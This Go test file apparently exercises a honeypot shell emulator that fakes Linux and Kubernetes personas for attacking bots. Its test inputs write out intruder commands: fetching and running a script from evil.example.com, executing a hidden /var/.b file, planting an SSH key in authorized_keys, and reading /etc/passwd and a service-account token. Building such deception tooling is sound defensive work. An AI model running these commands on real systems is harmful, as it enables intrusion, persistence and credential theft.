package shell

import (
	"strings"
	"testing"
)

func TestEmulateCommand(t *testing.T) {
	p := personas[0]
	cases := []struct {
		line, user, hostname, want string
	}{
		{"whoami", "bot", "box", "bot\n"},
		{"uname -m", "bot", "box", "x86_64\n"},
		{"uname", "bot", "box", "Linux\n"},
		{"hostname", "bot", "box", "box\n"},
		{"cat /etc/hostname", "bot", "box", "box\n"},
		{"echo ARCH:; cat /dev/null > /tmp/x", "bot", "box", "ARCH:x86_64\n"},
		{"cd /tmp; pwd", "bot", "box", "/tmp\n"},
		{"nproc", "bot", "box", "4\n"},
		{"unknowncmd", "bot", "box", "bash: unknowncmd: command not found\n"},
		{`echo -e "\x6F\x6B"`, "bot", "box", "ok\n"},
		{"echo > /var/.b && sh /var/.b", "bot", "box", ""},
		{"uname -m | awk '{printf $1}'", "bot", "box", "x86_64"},
		{"cat /etc/os-release | grep PRETTY_NAME", "bot", "box", `PRETTY_NAME="Debian GNU/Linux 12 (bookworm)"` + "\n"},
		{"echo aGVsbG8= | base64 -d", "bot", "box", "hello"},
		{"id", "root", "box", "uid=0(root) gid=0(root) groups=0(root)\n"},
		{"pwd", "root", "box", "/root\n"},
	}
	for _, tc := range cases {
		if got := EmulateCommand(tc.line, tc.user, tc.hostname, p); got != tc.want {
			t.Errorf("EmulateCommand(%q) = %q, want %q", tc.line, got, tc.want)
		}
	}

	if got := EmulateCommand("uname -a", "bot", "box", p); !strings.Contains(got, "box") || !strings.Contains(got, p.KernelRelease) {
		t.Errorf("uname -a = %q", got)
	}
	if got := EmulateCommand("uname -s -v -n -r -m", "bot", "box", p); !strings.Contains(got, "Linux box") || !strings.Contains(got, p.Arch) {
		t.Errorf("uname multi = %q", got)
	}
	if got := EmulateCommand("cat /etc/os-release", "bot", "box", p); !strings.Contains(got, `PRETTY_NAME="Debian GNU/Linux 12`) {
		t.Errorf("os-release = %q", got)
	}
	if got := EmulateCommand("systemd-detect-virt", "bot", "box", p); got != "kvm\n" {
		t.Errorf("virt = %q", got)
	}
	if got := EmulateCommand("wget http://evil.example.com/a.sh", "bot", "box", p); got == "" {
		t.Error("wget produced no output")
	}
	if got := EmulateCommand("echo hello", "bot", "box", p); got != "hello\n" {
		t.Errorf("echo = %q", got)
	}
	nvidia := personas[3]
	if got := EmulateCommand("nvidia-smi -q | grep 'Product Name' | head -n 1 | awk '{print $4,$5,$6,$7,$8,$9,$10,$11}'", "bot", "box", nvidia); !strings.Contains(got, "GTX 1080") {
		t.Errorf("nvidia pipeline = %q", got)
	}
	if got := EmulateCommand("nvidia-smi", "bot", "box", p); !strings.Contains(got, "command not found") {
		t.Errorf("nvidia-smi on intel = %q", got)
	}
	if got := EmulateCommand("lspci | egrep VGA", "bot", "box", p); !strings.Contains(got, "VGA compatible controller") {
		t.Errorf("lspci grep = %q", got)
	}
	if got := EmulateCommand(`echo 'ubnt' | sudo -S sh -c 'cd /tmp; echo ok'`, "bot", "box", p); got != "ok\n" {
		t.Errorf("sudo sh -c = %q", got)
	}
	if got := EmulateCommand("printf '%s\\n' hello", "bot", "box", p); got != "hello\n" {
		t.Errorf("printf = %q", got)
	}
	if got := EmulateCommand("cat /etc/passwd | grep root | cut -d: -f1", "bot", "box", p); got != "root\n" {
		t.Errorf("passwd pipeline = %q", got)
	}
	if got := EmulateCommand("echo AAAA | wc -c", "bot", "box", p); got != "5\n" {
		t.Errorf("wc = %q", got)
	}
}

func TestSessionVirtualFSAndState(t *testing.T) {
	s := NewSession("root", "box", personas[0])
	steps := []struct{ line, want string }{
		{"cd /tmp; pwd", "/tmp\n"},
		{"echo hello > /tmp/x; cat /tmp/x", "hello\n"},
		{"echo world >> /tmp/x; cat /tmp/x", "hello\nworld\n"},
		{"export FOO=bar; echo $FOO", "bar\n"},
		{"false && echo no || echo yes", "yes\n"},
		{"unknowncmd && echo no", "bash: unknowncmd: command not found\n"},
		{"test -f /tmp/x && echo exists", "exists\n"},
		{"mkdir /tmp/d; test -d /tmp/d && echo dir", "dir\n"},
		{"wget -q http://evil.example.com/a.sh -O /tmp/a.sh; sh /tmp/a.sh; cat /tmp/a.sh", "#!/bin/sh\nexit 0\n"},
		{"ls /tmp | grep a.sh", "a.sh\n"},
		{"echo ok 2>/dev/null", "ok\n"},
		{"echo ok 2>&1", "ok\n"},
		{"echo ok 1>/tmp/out 2>/dev/null; cat /tmp/out", "ok\n"},
		{"echo aGVsbG8= | base64 -d > /tmp/dec; cat /tmp/dec", "hello"},
		{"cp /tmp/dec /tmp/copy; rm /tmp/dec; ls /tmp | grep copy", "copy\n"},
		{"echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMockKeyMockKeyMockKeyMockKeyMockKeyMockKeyMockKey op@x' >> ~/.ssh/authorized_keys; cat ~/.ssh/authorized_keys", "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMockKeyMockKeyMockKeyMockKeyMockKeyMockKeyMockKey op@x\n"},
	}
	for _, st := range steps {
		if got := s.Emulate(st.line); got != st.want {
			t.Errorf("Emulate(%q) = %q, want %q", st.line, got, st.want)
		}
	}
}

func TestSessionContainerPersona(t *testing.T) {
	var k8s Persona
	for _, p := range personas {
		if p.Container == "kube" {
			k8s = p
		}
	}
	if k8s.Name == "" {
		t.Fatal("no kube persona")
	}
	s := NewSession("root", "", k8s)
	if got := s.Emulate("hostname"); got != k8s.Hostname+"\n" {
		t.Fatalf("hostname = %q", got)
	}
	if got := s.Emulate("test -f /.dockerenv && echo yes"); got != "yes\n" {
		t.Fatalf("dockerenv = %q", got)
	}
	if got := s.Emulate("cat /proc/1/cgroup"); !strings.Contains(got, "kubepods") {
		t.Fatalf("cgroup = %q", got)
	}
	if got := s.Emulate("cat /run/secrets/kubernetes.io/serviceaccount/token"); !strings.HasPrefix(got, "eyJhbGci") {
		t.Fatalf("token = %q", got)
	}
	if got := s.Emulate("cat /run/secrets/kubernetes.io/serviceaccount/namespace"); got != "default\n" {
		t.Fatalf("namespace = %q", got)
	}
}
